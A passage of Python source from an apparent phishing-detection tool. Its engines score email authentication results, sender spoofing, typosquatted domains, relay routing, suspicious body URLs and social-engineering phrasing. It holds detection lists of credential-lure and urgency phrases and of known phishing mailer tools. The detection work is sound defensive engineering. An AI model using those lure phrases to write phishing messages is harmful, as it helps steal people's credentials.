                engine=self.ENGINE_NAME, category="Structure",
                title="Missing Page Title",
                description="Page has no <title> tag — common in hastily assembled phishing kits",
                severity=Severity.LOW,
                evidence="No <title> tag found",
            ))

        # Data URI images (embedded logos to avoid detection)
        data_uri_images = [img for img in parsed.images if img.startswith("data:")]
        if data_uri_images:
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Structure",
                title="Embedded Data URI Images",
                description=f"{len(data_uri_images)} image(s) embedded as data URIs — hides logo sourcing from brand CDNs",
                severity=Severity.LOW,
                evidence=f"{len(data_uri_images)} data: URI image(s)",
            ))

        # Urgency language in page text
        urgency_phrases = [
            "account has been suspended", "account will be locked",
            "verify your identity", "confirm your account",
            "unusual activity", "unauthorized access",
            "expire", "24 hours", "48 hours", "immediately",
            "action required", "security alert", "confirm ownership",
            "failure to verify", "will be terminated",
            "update your payment", "billing information",
        ]
        text_lower = " ".join(parsed.all_text).lower()
        found_urgency = [p for p in urgency_phrases if p in text_lower]
        if found_urgency:
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Social Engineering",
                title=f"Urgency/Fear Language Detected ({len(found_urgency)} phrases)",
                description=f"Page uses social engineering pressure: {', '.join(found_urgency[:4])}",
                severity=Severity.MEDIUM,
                evidence="; ".join(found_urgency[:5]),
                mitre_id="T1566.003",
            ))


class RiskScorer:
    """Calculates overall phishing risk score."""

    def score(self, report: DecompilerReport):
        raw = sum(SEVERITY_WEIGHT.get(f.severity, 0) for f in report.findings)

        # Asymptotic curve for diminishing returns
        report.risk_score = min(100, round(100 * (1 - math.exp(-raw / 80.0)), 1))

        # Boost for especially dangerous combinations
        cats = set(f.category for f in report.findings)
        if "Credential Harvesting" in cats and "Data Exfiltration" in cats:
            report.risk_score = min(100, report.risk_score + 12)
        if "Brand Spoofing" in cats and "Credential Harvesting" in cats:
            report.risk_score = min(100, report.risk_score + 5)
        if "Kit Family" in cats:
            report.risk_score = min(100, report.risk_score + 8)
        if "Obfuscation" in cats and "Evasion" in cats:
            report.risk_score = min(100, report.risk_score + 5)
        # Email-specific combos
        if "Email Authentication" in cats and "Sender Spoofing" in cats:
            report.risk_score = min(100, report.risk_score + 10)
        if "Sender Spoofing" in cats and "Social Engineering" in cats:
            report.risk_score = min(100, report.risk_score + 8)
        if "Email Payload" in cats and "Sender Spoofing" in cats:
            report.risk_score = min(100, report.risk_score + 5)

        if report.risk_score >= 80:
            report.risk_level = "CRITICAL"
        elif report.risk_score >= 60:
            report.risk_level = "HIGH"
        elif report.risk_score >= 40:
            report.risk_level = "MEDIUM"
        elif report.risk_score >= 20:
            report.risk_level = "LOW"
        else:
            report.risk_level = "BENIGN"


# ═══════════════════════════════════════════════════════════════════════
# SECTION 14A — INPUT TYPE DETECTOR
# ═══════════════════════════════════════════════════════════════════════

def detect_input_type(content: str) -> str:
    """Auto-detect whether input is an HTML phishing page or email headers."""
    content_stripped = content.strip()
    lines = content_stripped.split("\n")

    # Strong HTML indicators
    html_score = 0
    if re.search(r'<!DOCTYPE\s+html|<html|<head|<body', content_stripped, re.I):
        html_score += 30
    if re.search(r'<form|<input|<script|<style', content_stripped, re.I):
        html_score += 20
    if content_stripped.strip().startswith("<"):
        html_score += 10

    # Strong email header indicators
    email_score = 0
    header_patterns = [
        r'^(?:From|To|Subject|Date|Message-ID|MIME-Version|Content-Type|Received|Return-Path|Reply-To)\s*:',
        r'^X-[\w-]+\s*:',
        r'^Delivered-To\s*:',
        r'^Authentication-Results\s*:',
        r'^ARC-[\w-]+\s*:',
        r'^DKIM-Signature\s*:',
    ]
    header_hits = 0
    for line in lines[:50]:  # check first 50 lines
        for pat in header_patterns:
            if re.match(pat, line, re.I):
                header_hits += 1
                break

    if header_hits >= 3:
        email_score += 40
    elif header_hits >= 1:
        email_score += 15

    if re.search(r'^Received:\s*from', content_stripped, re.I | re.M):
        email_score += 20
    if re.search(r'^(?:SPF|DKIM|DMARC)\s*[:=]|spf=|dkim=|dmarc=', content_stripped, re.I | re.M):
        email_score += 15
    if re.search(r'^Message-ID\s*:', content_stripped, re.I | re.M):
        email_score += 10

    return "email_header" if email_score > html_score else "phishing_page"


# ═══════════════════════════════════════════════════════════════════════
# SECTION 14B — EMAIL HEADER PARSER
# ═══════════════════════════════════════════════════════════════════════

class EmailHeaderParser:
    """Parses raw email headers into structured data."""

    def parse(self, raw: str) -> Dict:
        """Parse raw email text into headers dict and body."""
        headers = defaultdict(list)
        body = ""
        current_key = None
        current_val = ""
        in_body = False
        lines = raw.replace("\r\n", "\n").split("\n")

        for line in lines:
            if in_body:
                body += line + "\n"
                continue

            # Empty line separates headers from body
            if line.strip() == "" and current_key:
                if current_key:
                    headers[current_key].append(current_val.strip())
                in_body = True
                current_key = None
                current_val = ""
                continue

            # Continuation line (starts with whitespace)
            if line and line[0] in (" ", "\t") and current_key:
                current_val += " " + line.strip()
                continue

            # New header
            m = re.match(r'^([\w-]+)\s*:\s*(.*)', line)
            if m:
                if current_key:
                    headers[current_key].append(current_val.strip())
                current_key = m.group(1)
                current_val = m.group(2)
            elif not line.strip() and not current_key:
                # blank line before any headers — might be body-only
                in_body = True

        # Flush last header
        if current_key:
            headers[current_key].append(current_val.strip())

        return dict(headers), body.strip()


# ═══════════════════════════════════════════════════════════════════════
# SECTION 14C — ENGINE 9: EMAIL AUTHENTICATION ANALYZER
# ═══════════════════════════════════════════════════════════════════════

class EmailAuthEngine:
    """Analyzes SPF, DKIM, and DMARC authentication results."""

    ENGINE_NAME = "Email Authentication"

    def analyze(self, headers: Dict, body: str, raw: str, report: DecompilerReport):
        auth_results = {
            "spf": {"result": "not found", "details": ""},
            "dkim": {"result": "not found", "details": ""},
            "dmarc": {"result": "not found", "details": ""},
        }

        # Gather all Authentication-Results headers
        auth_headers = []
        for key in headers:
            if key.lower() in ("authentication-results", "arc-authentication-results"):
                auth_headers.extend(headers[key])

        combined_auth = " ".join(auth_headers).lower()

        # ── SPF ──
        spf_match = re.search(r'spf\s*=\s*(pass|fail|softfail|neutral|none|temperror|permerror)', combined_auth)
        if spf_match:
            result = spf_match.group(1)
            auth_results["spf"]["result"] = result
            # Get detail
            spf_detail = re.search(r'spf=\S+\s+\(([^)]+)\)', combined_auth)
            if spf_detail:
                auth_results["spf"]["details"] = spf_detail.group(1)

            if result == "pass":
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Email Authentication",
                    title="SPF: PASS",
                    description="Sender IP is authorized by the domain's SPF record",
                    severity=Severity.INFO,
                    evidence=f"spf={result}",
                ))
            elif result in ("fail", "softfail"):
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Email Authentication",
                    title=f"SPF: {result.upper()} — Sender IP Not Authorized",
                    description=f"Sending server is NOT authorized by the domain's SPF record — strong spoofing indicator",
                    severity=Severity.CRITICAL if result == "fail" else Severity.HIGH,
                    evidence=f"spf={result}",
                    mitre_id="T1566.001",
                ))
            elif result in ("none", "neutral"):
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Email Authentication",
                    title=f"SPF: {result.upper()} — No SPF Policy",
                    description="Domain has no SPF policy or a neutral policy — cannot verify sender authorization",
                    severity=Severity.MEDIUM,
                    evidence=f"spf={result}",
                ))
        else:
            # Check for standalone SPF headers
            for key in headers:
                if key.lower() == "received-spf":
                    val = headers[key][0].lower()
                    spf_result = re.match(r'(pass|fail|softfail|neutral|none)', val)
                    if spf_result:
                        result = spf_result.group(1)
                        auth_results["spf"]["result"] = result
                        sev = Severity.CRITICAL if result == "fail" else Severity.HIGH if result == "softfail" else Severity.INFO
                        report.findings.append(Finding(
                            engine=self.ENGINE_NAME, category="Email Authentication",
                            title=f"SPF: {result.upper()}",
                            description=f"Received-SPF header indicates: {result}",
                            severity=sev,
                            evidence=val[:150],
                            mitre_id="T1566.001" if result in ("fail", "softfail") else "",
                        ))
                    break

        # ── DKIM ──
        dkim_match = re.search(r'dkim\s*=\s*(pass|fail|neutral|none|temperror|permerror|policy)', combined_auth)
        if dkim_match:
            result = dkim_match.group(1)
            auth_results["dkim"]["result"] = result
            dkim_detail = re.search(r'dkim=\S+.*?header\.(d|i|s)=([^\s;]+)', combined_auth)
            if dkim_detail:
                auth_results["dkim"]["details"] = f"{dkim_detail.group(1)}={dkim_detail.group(2)}"

            if result == "pass":
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Email Authentication",
                    title="DKIM: PASS",
                    description="DKIM signature verified — message integrity confirmed from signing domain",
                    severity=Severity.INFO,
                    evidence=f"dkim={result} {auth_results['dkim']['details']}",
                ))
            elif result == "fail":
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Email Authentication",
                    title="DKIM: FAIL — Signature Invalid",
                    description="DKIM signature verification failed — message may have been tampered with or sender spoofed",
                    severity=Severity.CRITICAL,
                    evidence=f"dkim={result}",
                    mitre_id="T1566.001",
                ))
        else:
            # Check for DKIM-Signature header existence
            has_dkim_sig = any(k.lower() == "dkim-signature" for k in headers)
            if has_dkim_sig:
                auth_results["dkim"]["result"] = "present (not validated)"
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Email Authentication",
                    title="DKIM Signature Present (Validation Unknown)",
                    description="DKIM-Signature header exists but no Authentication-Results showing validation",
                    severity=Severity.LOW,
                    evidence="DKIM-Signature header present",
                ))

        # ── DMARC ──
        dmarc_match = re.search(r'dmarc\s*=\s*(pass|fail|none|bestguesspass)', combined_auth)
        if dmarc_match:
            result = dmarc_match.group(1)
            auth_results["dmarc"]["result"] = result
            dmarc_detail = re.search(r'dmarc=\S+.*?header\.from=([^\s;]+)', combined_auth)
            if dmarc_detail:
                auth_results["dmarc"]["details"] = f"from={dmarc_detail.group(1)}"

            if result == "pass":
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Email Authentication",
                    title="DMARC: PASS",
                    description="DMARC alignment check passed — From domain is authenticated",
                    severity=Severity.INFO,
                    evidence=f"dmarc={result}",
                ))
            elif result == "fail":
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Email Authentication",
                    title="DMARC: FAIL — Domain Alignment Failed",
                    description="DMARC failed — the From domain does not align with SPF/DKIM authenticated domains. Strong spoofing indicator.",
                    severity=Severity.CRITICAL,
                    evidence=f"dmarc={result}",
                    mitre_id="T1566.001",
                ))

        # ── No Auth At All ──
        if all(v["result"] == "not found" for v in auth_results.values()):
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Email Authentication",
                title="No Authentication Results Found",
                description="No SPF, DKIM, or DMARC results present — cannot verify sender authenticity",
                severity=Severity.HIGH,
                evidence="No Authentication-Results or Received-SPF headers",
                mitre_id="T1566.001",
            ))

        report.email_auth = auth_results


# ═══════════════════════════════════════════════════════════════════════
# SECTION 14D — ENGINE 10: SENDER SPOOFING DETECTOR
# ═══════════════════════════════════════════════════════════════════════

class SenderSpoofingEngine:
    """Detects From/Return-Path/Reply-To mismatches and display name tricks."""

    ENGINE_NAME = "Sender Spoofing"

    def _extract_email(self, value):
        """Extract email address from a header value like 'Name <email@example.com>'."""
        m = re.search(r'<([^>]+)>', value)
        if m:
            return m.group(1).lower().strip()
        m = re.search(r'([a-zA-Z0-9_.+-]+@[a-zA-Z0-9-]+\.[a-zA-Z]{2,})', value)
        if m:
            return m.group(1).lower().strip()
        return value.lower().strip()

    def _extract_domain(self, email):
        parts = email.split("@")
        return parts[1] if len(parts) == 2 else ""

    def _extract_display_name(self, value):
        m = re.match(r'^"?([^"<]+)"?\s*<', value)
        if m:
            return m.group(1).strip()
        return ""

    def analyze(self, headers: Dict, body: str, raw: str, report: DecompilerReport):
        sender_info = {
            "from_email": "", "from_display": "", "from_domain": "",
            "return_path": "", "return_path_domain": "",
            "reply_to": "", "reply_to_domain": "",
            "envelope_from": "",
            "mismatches": [],
        }

        # Extract From
        from_vals = headers.get("From", headers.get("from", []))
        if from_vals:
            from_raw = from_vals[0]
            sender_info["from_email"] = self._extract_email(from_raw)
            sender_info["from_display"] = self._extract_display_name(from_raw)
            sender_info["from_domain"] = self._extract_domain(sender_info["from_email"])

        # Extract Return-Path
        rp_vals = headers.get("Return-Path", headers.get("return-path", []))
        if rp_vals:
            sender_info["return_path"] = self._extract_email(rp_vals[0])
            sender_info["return_path_domain"] = self._extract_domain(sender_info["return_path"])

        # Extract Reply-To
        rt_vals = headers.get("Reply-To", headers.get("reply-to", []))
        if rt_vals:
            sender_info["reply_to"] = self._extract_email(rt_vals[0])
            sender_info["reply_to_domain"] = self._extract_domain(sender_info["reply_to"])

        # ── From / Return-Path Mismatch ──
        if (sender_info["from_domain"] and sender_info["return_path_domain"] and
                sender_info["from_domain"] != sender_info["return_path_domain"]):
            sender_info["mismatches"].append("From ≠ Return-Path domain")
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Sender Spoofing",
                title="From / Return-Path Domain Mismatch",
                description=f"From domain '{sender_info['from_domain']}' differs from Return-Path domain '{sender_info['return_path_domain']}' — bounce address goes to a different domain",
                severity=Severity.HIGH,
                evidence=f"From: {sender_info['from_email']} | Return-Path: {sender_info['return_path']}",
                mitre_id="T1566.001",
            ))

        # ── From / Reply-To Mismatch ──
        if (sender_info["from_domain"] and sender_info["reply_to_domain"] and
                sender_info["from_domain"] != sender_info["reply_to_domain"]):
            sender_info["mismatches"].append("From ≠ Reply-To domain")
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Sender Spoofing",
                title="From / Reply-To Domain Mismatch",
                description=f"From domain '{sender_info['from_domain']}' differs from Reply-To domain '{sender_info['reply_to_domain']}' — replies go to a different domain",
                severity=Severity.HIGH,
                evidence=f"From: {sender_info['from_email']} | Reply-To: {sender_info['reply_to']}",
                mitre_id="T1566.001",
            ))

        # ── Display Name Spoofing ──
        display = sender_info["from_display"].lower()
        if display:
            # Check if display name contains a domain that differs from actual From domain
            display_domain = re.search(r'[a-z0-9-]+\.[a-z]{2,}', display)
            if display_domain:
                dd = display_domain.group(0)
                if dd != sender_info["from_domain"] and dd in [d.lower() for sigs in BRAND_SIGNATURES.values() for d in sigs["domains"]]:
                    sender_info["mismatches"].append("Display name spoofs brand domain")
                    report.findings.append(Finding(
                        engine=self.ENGINE_NAME, category="Sender Spoofing",
                        title="Display Name Domain Spoofing",
                        description=f"Display name contains '{dd}' but actual From domain is '{sender_info['from_domain']}'",
                        severity=Severity.CRITICAL,
                        evidence=f'"{sender_info["from_display"]}" <{sender_info["from_email"]}>',
                        mitre_id="T1566.001",
                    ))

            # Check if display name impersonates known brands
            for brand, sigs in BRAND_SIGNATURES.items():
                brand_kws = [brand.lower()] + [k.lower() for k in sigs["keywords"][:3]]
                for kw in brand_kws:
                    if kw in display and sender_info["from_domain"] not in [d.lower() for d in sigs["domains"]]:
                        sender_info["mismatches"].append(f"Display name impersonates {brand}")
                        report.findings.append(Finding(
                            engine=self.ENGINE_NAME, category="Sender Spoofing",
                            title=f"Display Name Impersonates {brand}",
                            description=f"Sender display name contains '{kw}' but sends from '{sender_info['from_domain']}' (not a legitimate {brand} domain)",
                            severity=Severity.HIGH,
                            evidence=f'Display: "{sender_info["from_display"]}" | Domain: {sender_info["from_domain"]}',
                            mitre_id="T1566.001",
                        ))
                        break
                else:
                    continue
                break

        # ── Suspicious From patterns ──
        from_email = sender_info["from_email"]
        if from_email:
            # Freemail sending as corporate
            freemail_domains = {"gmail.com", "yahoo.com", "hotmail.com", "outlook.com",
                                "aol.com", "protonmail.com", "mail.com", "yandex.com",
                                "icloud.com", "zoho.com", "gmx.com"}
            if sender_info["from_domain"] in freemail_domains:
                # Check if display name claims corporate identity
                corp_words = ["inc", "corp", "llc", "ltd", "bank", "security", "support",
                              "admin", "helpdesk", "billing", "team", "department"]
                if any(w in display for w in corp_words):
                    report.findings.append(Finding(
                        engine=self.ENGINE_NAME, category="Sender Spoofing",
                        title="Freemail With Corporate Display Name",
                        description=f"Sends from freemail ({sender_info['from_domain']}) but display name claims corporate identity",
                        severity=Severity.HIGH,
                        evidence=f'"{sender_info["from_display"]}" <{from_email}>',
                        mitre_id="T1566.001",
                    ))

            # Lookalike domain detection (simple homoglyph check)
            for brand, sigs in BRAND_SIGNATURES.items():
                for legit_domain in sigs["domains"][:3]:
                    legit_base = legit_domain.split(".")[0]
                    from_base = sender_info["from_domain"].split(".")[0] if sender_info["from_domain"] else ""
                    if from_base and from_base != legit_base:
                        # Check edit distance for typosquatting
                        if (len(from_base) == len(legit_base) and
                                sum(a != b for a, b in zip(from_base, legit_base)) <= 2 and
                                sum(a != b for a, b in zip(from_base, legit_base)) >= 1):
                            report.findings.append(Finding(
                                engine=self.ENGINE_NAME, category="Sender Spoofing",
                                title=f"Possible Typosquatting: {sender_info['from_domain']}",
                                description=f"Domain '{sender_info['from_domain']}' is suspiciously similar to '{legit_domain}' (1-2 character difference)",
                                severity=Severity.CRITICAL,
                                evidence=f"{sender_info['from_domain']} ≈ {legit_domain}",
                                mitre_id="T1583.001",
                            ))
                            break

        report.email_sender_analysis = sender_info


# ═══════════════════════════════════════════════════════════════════════
# SECTION 14E — ENGINE 11: RECEIVED CHAIN / ROUTING ANALYZER
# ═══════════════════════════════════════════════════════════════════════

class RoutingAnalysisEngine:
    """Traces the Received header chain and identifies suspicious relays."""

    ENGINE_NAME = "Routing Analysis"

    PRIVATE_IP_RANGES = [
        r'^127\.', r'^10\.', r'^172\.(1[6-9]|2\d|3[01])\.', r'^192\.168\.',
        r'^0\.', r'^255\.', r'^169\.254\.',
    ]

    def analyze(self, headers: Dict, body: str, raw: str, report: DecompilerReport):
        received_headers = headers.get("Received", headers.get("received", []))
        hops = []

        for i, recv in enumerate(received_headers):
            hop = {"index": i, "raw": recv[:300]}

            # Extract "from <host>"
            from_match = re.search(r'from\s+([\w.-]+)', recv, re.I)
            if from_match:
                hop["from_host"] = from_match.group(1)

            # Extract "by <host>"
            by_match = re.search(r'by\s+([\w.-]+)', recv, re.I)
            if by_match:
                hop["by_host"] = by_match.group(1)

            # Extract IPs
            ips = re.findall(r'\[?(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\]?', recv)
            hop["ips"] = ips

            # Extract timestamp
            ts_match = re.search(r';\s*(.+?)$', recv)
            if ts_match:
                hop["timestamp"] = ts_match.group(1).strip()

            # Extract protocol
            proto_match = re.search(r'with\s+(ESMTP\w*|SMTP\w*|HTTP\w*|LMTP)', recv, re.I)
            if proto_match:
                hop["protocol"] = proto_match.group(1)

            # Check for TLS
            hop["tls"] = bool(re.search(r'TLS|SSL|STARTTLS|tls', recv, re.I))

            hops.append(hop)

        report.email_hops = hops

        if not hops:
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Routing",
                title="No Received Headers Found",
                description="Missing Received chain — message origin cannot be traced (possible header stripping)",
                severity=Severity.HIGH,
                evidence="No Received: headers",
                mitre_id="T1566.001",
            ))
            return

        # ── Routing Summary ──
        report.findings.append(Finding(
            engine=self.ENGINE_NAME, category="Routing",
            title=f"Email Traversed {len(hops)} Hop(s)",
            description=f"Received chain contains {len(hops)} relay hops from origin to destination",
            severity=Severity.INFO,
            evidence=f"{len(hops)} Received headers",
        ))

        # ── Check for unencrypted hops ──
        unencrypted = [h for h in hops if not h.get("tls", False)]
        if unencrypted:
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Routing",
                title=f"{len(unencrypted)} Unencrypted Relay Hop(s)",
                description="One or more hops transmitted without TLS — credentials/content exposed in transit",
                severity=Severity.MEDIUM,
                evidence="Hops without TLS: " + ", ".join(h.get("from_host", "hop-" + str(h["index"])) for h in unencrypted[:3]),
            ))

        # ── Extract and check origin IP (last Received = first hop) ──
        if hops:
            origin = hops[-1]  # reversed order
            origin_ips = origin.get("ips", [])
            for ip in origin_ips:
                is_private = any(re.match(p, ip) for p in self.PRIVATE_IP_RANGES)
                if not is_private:
                    report.findings.append(Finding(
                        engine=self.ENGINE_NAME, category="Routing",
                        title=f"Origin Sending IP: {ip}",
                        description=f"Email originated from IP {ip} (first public relay in chain)",
                        severity=Severity.INFO,
                        evidence=f"IP: {ip} from hop: {origin.get('from_host', 'unknown')}",
                    ))
                    report.iocs.append(IOC("ip", ip, "Origin sending IP from Received chain"))
                    break

        # ── Check for suspicious relay patterns ──
        all_from_hosts = [h.get("from_host", "").lower() for h in hops if h.get("from_host")]

        # Dynamic DNS / suspicious relay hostnames
        suspicious_patterns = [
            r'dynamic', r'dsl', r'dhcp', r'pool', r'cable', r'dialup',
            r'residential', r'broadband', r'mobile', r'ppp',
        ]
        for host in all_from_hosts:
            for pat in suspicious_patterns:
                if re.search(pat, host, re.I):
                    report.findings.append(Finding(
                        engine=self.ENGINE_NAME, category="Routing",
                        title=f"Suspicious Relay Hostname: {host}",
                        description=f"Relay hostname '{host}' suggests residential/dynamic IP — legitimate mail servers don't use these",
                        severity=Severity.HIGH,
                        evidence=f"from {host} (pattern: {pat})",
                        mitre_id="T1566.001",
                    ))
                    break

        # ── Header injection check (multiple From or conflicting headers) ──
        from_count = len(headers.get("From", headers.get("from", [])))
        if from_count > 1:
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Routing",
                title="Multiple From Headers Detected",
                description=f"Found {from_count} From headers — possible header injection attack",
                severity=Severity.CRITICAL,
                evidence=f"{from_count} From headers",
                mitre_id="T1566.001",
            ))


# ═══════════════════════════════════════════════════════════════════════
# SECTION 14F — ENGINE 12: EMAIL PAYLOAD URL ANALYZER
# ═══════════════════════════════════════════════════════════════════════

class EmailPayloadEngine:
    """Extracts and analyzes URLs from email body, cross-references with brand/kit databases."""

    ENGINE_NAME = "Email Payload Analysis"

    def analyze(self, headers: Dict, body: str, raw: str, report: DecompilerReport):
        # Extract all URLs from entire email (headers + body)
        url_pattern = r'https?://[^\s"\'<>\)\]}{,]+'
        all_urls = list(set(re.findall(url_pattern, raw)))
        all_urls = [u.rstrip(".,;:)>") for u in all_urls]

        # Separate body URLs from header URLs
        body_urls = list(set(re.findall(url_pattern, body))) if body else []
        body_urls = [u.rstrip(".,;:)>") for u in body_urls]
        report.email_urls = body_urls

        if not all_urls:
            return

        report.findings.append(Finding(
            engine=self.ENGINE_NAME, category="Email Payload",
            title=f"Found {len(all_urls)} URL(s) in Email ({len(body_urls)} in body)",
            description="URLs extracted from email headers and body for analysis",
            severity=Severity.INFO,
            evidence=f"{len(body_urls)} body URLs, {len(all_urls) - len(body_urls)} header URLs",
        ))

        # ── Check URLs against brand domains (legitimate vs suspicious) ──
        legitimate_domains = set()
        for sigs in BRAND_SIGNATURES.values():
            for d in sigs["domains"]:
                legitimate_domains.add(d.lower())

        suspicious_tlds = {".tk", ".ml", ".ga", ".cf", ".gq", ".xyz", ".top", ".buzz",
                          ".club", ".icu", ".work", ".rest", ".fit", ".casa", ".cyou",
                          ".ru", ".cn", ".pw", ".cc"}

        for url in body_urls:
            domain_m = re.search(r'https?://([a-zA-Z0-9.-]+)', url)
            if not domain_m:
                continue
            domain = domain_m.group(1).lower()

            # Add as IOC
            report.iocs.append(IOC("url", url, "URL in email body"))
            report.iocs.append(IOC("domain", domain, "Domain from email body URL"))

            # Check for brand impersonation in URL path/subdomain
            for brand, sigs in BRAND_SIGNATURES.items():
                legit_domains = [d.lower() for d in sigs["domains"]]
                # URL contains brand keyword but domain isn't legitimate
                brand_in_url = any(kw.lower() in url.lower() for kw in [brand.lower()] + sigs["keywords"][:3])
                domain_legit = any(domain.endswith(ld) for ld in legit_domains)

                if brand_in_url and not domain_legit:
                    report.findings.append(Finding(
                        engine=self.ENGINE_NAME, category="Email Payload",
                        title=f"URL Spoofs {brand} Brand",
                        description=f"URL contains '{brand}' keywords but hosts on non-legitimate domain '{domain}'",
                        severity=Severity.CRITICAL,
                        evidence=url[:200],
                        mitre_id="T1566.002",
                    ))
                    # Add brand match
                    existing = [b for b in report.brand_matches if b.brand == brand]
                    if existing:
                        existing[0].confidence = min(100, existing[0].confidence + 20)
                        existing[0].indicators.append(f"URL: {url[:80]}")
                    else:
                        report.brand_matches.append(BrandMatch(
                            brand=brand, confidence=60,
                            indicators=[f"URL in body: {url[:80]}"]
                        ))
                    break

            # Check suspicious TLDs
            for tld in suspicious_tlds:
                if domain.endswith(tld):
                    report.findings.append(Finding(
                        engine=self.ENGINE_NAME, category="Email Payload",
                        title=f"Suspicious TLD in Body URL: {tld}",
                        description=f"URL uses TLD '{tld}' commonly associated with phishing: {url[:120]}",
                        severity=Severity.HIGH,
                        evidence=url[:200],
                        mitre_id="T1566.002",
                    ))
                    break

            # Check for URL shorteners
            shorteners = ["bit.ly", "tinyurl.com", "t.co", "goo.gl", "ow.ly", "is.gd",
                          "buff.ly", "rebrand.ly", "bl.ink", "short.io", "cutt.ly"]
            if any(domain == s for s in shorteners):
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Email Payload",
                    title=f"URL Shortener Used: {domain}",
                    description=f"Shortened URL hides true destination — common phishing technique",
                    severity=Severity.HIGH,
                    evidence=url[:200],
                    mitre_id="T1566.002",
                ))

            # Check for IP-based URLs
            if re.match(r'https?://\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}', url):
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Email Payload",
                    title="IP-Based URL (No Domain)",
                    description=f"URL uses raw IP address instead of domain — strong phishing indicator",
                    severity=Severity.CRITICAL,
                    evidence=url[:200],
                    mitre_id="T1566.002",
                ))

        # ── Check for data: URIs in body ──
        data_uris = re.findall(r'data:[^;]+;base64,[A-Za-z0-9+/=]+', body or "")
        if data_uris:
            report.findings.append(Finding(
                engine=self.ENGINE_NAME, category="Email Payload",
                title=f"Data URI(s) in Email Body ({len(data_uris)})",
                description="Base64-encoded data URIs found — may contain hidden content or tracking",
                severity=Severity.MEDIUM,
                evidence=f"{len(data_uris)} data: URI(s)",
            ))


# ═══════════════════════════════════════════════════════════════════════
# SECTION 14G — ENGINE 13: EMAIL SOCIAL ENGINEERING & HEADER ANOMALIES
# ═══════════════════════════════════════════════════════════════════════

class EmailSocialEngineeringEngine:
    """Detects social engineering indicators and suspicious X-headers in emails."""

    ENGINE_NAME = "Email Social Engineering"

    def analyze(self, headers: Dict, body: str, raw: str, report: DecompilerReport):

        # ── Subject Line Analysis ──
        subjects = headers.get("Subject", headers.get("subject", []))
        if subjects:
            subject = subjects[0]
            urgency_patterns = [
                (r'urgent|immediate|asap|action required|act now', "Urgency pressure"),
                (r'account.*(?:suspend|lock|terminat|clos|restrict|limit)', "Account threat"),
                (r'verify.*(?:account|identity|information)', "Verification demand"),
                (r'password.*(?:expir|reset|chang|update)', "Password scare"),
                (r'unusual.*(?:activity|sign.?in|login|access)', "Unusual activity alert"),
                (r'security.*(?:alert|warning|notice|update)', "Security scare"),
                (r'confirm.*(?:payment|transaction|order|delivery)', "Confirm payment"),
                (r'invoice|receipt|statement|billing', "Financial document lure"),
                (r'you(?:\'ve)?\s+won|congratulations|winner|lottery|prize', "Prize/lottery scam"),
                (r'(?:re|fw|fwd)\s*:\s*(?:re|fw|fwd)\s*:', "Fake thread (nested Re/Fwd)"),
                (r'\[external\]|\[caution\]', "External email warning present"),
            ]

            subject_lower = subject.lower()
            for pat, name in urgency_patterns:
                if re.search(pat, subject_lower, re.I):
                    sev = Severity.HIGH if "threat" in name or "scare" in name else Severity.MEDIUM
                    report.findings.append(Finding(
                        engine=self.ENGINE_NAME, category="Social Engineering",
                        title=f"Subject: {name}",
                        description=f"Subject line uses social engineering tactic: '{subject[:80]}'",
                        severity=sev,
                        evidence=f"Subject: {subject[:120]}",
                        mitre_id="T1566.001",
                    ))

        # ── Body Content Analysis ──
        body_lower = (body or "").lower()
        if body_lower:
            body_urgency = [
                "your account has been", "verify your identity", "confirm your account",
                "failure to respond", "within 24 hours", "within 48 hours",
                "click here to verify", "click the link below", "click the button below",
                "dear customer", "dear user", "dear valued",
                "do not share this", "this is automated",
                "we have detected", "suspicious activity",
                "update your payment", "payment method",
                "enter your credentials", "sign in to continue",
            ]
            found = [p for p in body_urgency if p in body_lower]
            if found:
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Social Engineering",
                    title=f"Body Contains {len(found)} Phishing Phrase(s)",
                    description=f"Social engineering language detected: {', '.join(found[:4])}",
                    severity=Severity.MEDIUM if len(found) < 3 else Severity.HIGH,
                    evidence="; ".join(found[:5]),
                    mitre_id="T1566.001",
                ))

            # Generic greeting (no personalization)
            if re.search(r'dear\s+(customer|user|sir|madam|account\s*holder|valued\s+member)', body_lower):
                report.findings.append(Finding(
                    engine=self.ENGINE_NAME, category="Social Engineering",
                    title="Generic Greeting (No Personalization)",
                    description="Email uses generic 'Dear Customer/User' — legitimate services typically address you by name",
                    severity=Severity.LOW,
                    evidence="Generic salutation detected",
                    mitre_id="T1566.001",
                ))

        # ── Suspicious X-Headers ──
        suspicious_x_headers = [
            ("X-Mailer", [
                (r'PHPMailer|SwiftMailer|phpmail', "PHP mass-mailer", Severity.HIGH),
                (r'Microsoft CDO|MIME::Lite|Go-http-client', "Automated mailer", Severity.MEDIUM),
                (r'King Phisher|Gophish|SET', "Known phishing tool", Severity.CRITICAL),
            ]),
            ("X-Originating-IP", [
                (r'\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}', "Originating IP exposed", Severity.INFO),
            ]),
            ("X-PM-Message-Id", [
                (r'.+', "Sent via Postmark (transactional service)", Severity.LOW),
            ]),
            ("X-SES-Outgoing", [
                (r'.+', "Sent via Amazon SES", Severity.LOW),
            ]),
            ("X-Mailgun-Sid", [
                (r'.+', "Sent via Mailgun", Severity.LOW),
            ]),
        ]

        for header_name, patterns in suspicious_x_headers:
            vals = headers.get(header_name, [])
            for val in vals:
                for pat, desc, sev in patterns:
                    if re.search(pat, val, re.I):
                        report.findings.append(Finding(
